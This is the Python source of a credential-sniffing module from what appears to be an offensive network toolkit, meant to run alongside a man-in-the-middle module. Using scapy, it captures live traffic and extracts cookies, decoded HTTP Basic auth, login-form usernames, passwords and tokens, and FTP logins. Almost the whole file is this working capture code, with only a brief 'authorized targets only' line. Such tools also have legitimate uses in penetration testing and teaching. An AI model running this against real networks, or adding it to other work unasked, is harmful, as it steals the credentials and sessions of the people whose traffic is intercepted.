"""creds — live dissection of sniffed traffic for cleartext credentials.

Sniffs an interface and pulls out HTTP requests (host/path), cookies, HTTP Basic
auth, login-form fields, and cleartext protocol credentials (FTP, etc.) as they
go by. Most useful while `mitm` redirects a target's traffic through this host.

Needs root. Authorized targets only.
"""
from __future__ import annotations

import asyncio
import base64
import queue
import re
from typing import AsyncIterator

from ..base import NetTool
from ..models import Category, Danger, Event, Param, ParamType, ToolSpec

_CRED_KEYS = re.compile(
    r"(user(name)?|login|email|pass(word|wd)?|pwd|pin|token)=([^&\s]+)", re.I)
_FTP_RE = re.compile(r"^(USER|PASS)\s+(.+)$", re.I)


class Creds(NetTool):
    spec = ToolSpec(
        id="creds",
        name="Credential Sniffer",
        category=Category.MITM,
        danger=Danger.OFFENSIVE,
        summary="Extract cleartext creds, cookies, and HTTP requests from live traffic.",
        requires=["scapy"],
        needs_root=True,
        doc="""
        Sniffs an interface and dissects each packet for sensitive cleartext:
        HTTP method/host/path, Cookie headers, HTTP Basic auth (decoded), login-form
        fields (user/pass/email/token=…), and simple protocol logins such as FTP
        USER/PASS. Run `mitm` first so the target's traffic flows through this host;
        then start this on the same interface.

        Only sees cleartext — TLS-encrypted traffic shows the host (via SNI/HTTP
        CONNECT) but not contents. Needs root. Authorized targets only. Cancel the
        job to stop.
        """,
        params=[
            Param("interface", required=True, help="Interface to sniff.",
                  placeholder="en0 / eth0"),
            Param("filter", default="tcp", help="BPF filter.",
                  placeholder="tcp port 80 or tcp port 21"),
        ],
    )

    async def run(self, **params) -> AsyncIterator[Event]:
        p = self._coerce(params)
        iface = p["interface"]
        if not iface:
            yield Event.error("interface is required")
            return
        try:
            from scapy.all import AsyncSniffer, TCP, Raw, IP  # type: ignore
        except ImportError:
            yield Event.error("scapy not installed — pip install scapy")
            return

        out: "queue.Queue[str]" = queue.Queue()

        def handle(pkt) -> None:
            if not pkt.haslayer(Raw) or not pkt.haslayer(IP):
                return
            try:
                payload = bytes(pkt[Raw].load).decode("utf-8", "replace")
            except Exception:
                return
            src = pkt[IP].src
            dst = pkt[IP].dst
            dport = pkt[TCP].dport if pkt.haslayer(TCP) else 0

            # HTTP request line + interesting headers.
            if re.match(r"^(GET|POST|PUT|HEAD|DELETE) ", payload):
                line = payload.splitlines()[0]
                host = _header(payload, "Host")
                out.put(f"HTTP  {src} -> {host or dst}  {line}")
                cookie = _header(payload, "Cookie")
                if cookie:
                    out.put(f"  cookie: {cookie[:200]}")
                auth = _header(payload, "Authorization")
                if auth and auth.lower().startswith("basic "):
                    try:
                        dec = base64.b64decode(auth.split(None, 1)[1]).decode("utf-8", "replace")
                        out.put(f"  !! basic-auth: {dec}")
                    except Exception:
                        pass
                # POST body form fields.
                body = payload.split("\r\n\r\n", 1)[-1]
                for m in _CRED_KEYS.finditer(body):
                    out.put(f"  !! form {m.group(1)}={m.group(5)}")
                return

            # Cleartext FTP and similar line protocols.
            for raw_line in payload.splitlines():
                fm = _FTP_RE.match(raw_line.strip())
                if fm:
                    out.put(f"FTP   {src}:{dport}  !! {fm.group(1).upper()} {fm.group(2)}")

        sniffer = AsyncSniffer(iface=iface, filter=p["filter"], prn=handle, store=False)
        try:
            sniffer.start()
        except PermissionError:
            yield Event.error("permission denied — sniffing needs root (sudo)")
            return
        except Exception as exc:  # noqa: BLE001
            yield Event.error(f"could not start sniffer: {exc}")
            return

        yield Event.line(f"; dissecting {iface} ({p['filter']}) — cleartext only")
        yield Event.status("running — cancel the job to stop")
        found = 0
        try:
            while True:
                try:
                    msg = out.get_nowait()
                    if "!!" in msg:
                        found += 1
                    yield Event.line(msg)
                except queue.Empty:
                    await asyncio.sleep(0.2)
        except asyncio.CancelledError:
            sniffer.stop()
            yield Event.result({"credentials_found": found}, text=f"stopped — {found} credential hit(s)")
            raise


def _header(payload: str, name: str) -> str:
    m = re.search(rf"^{re.escape(name)}:\s*(.+)$", payload, re.I | re.M)
    return m.group(1).strip() if m else ""
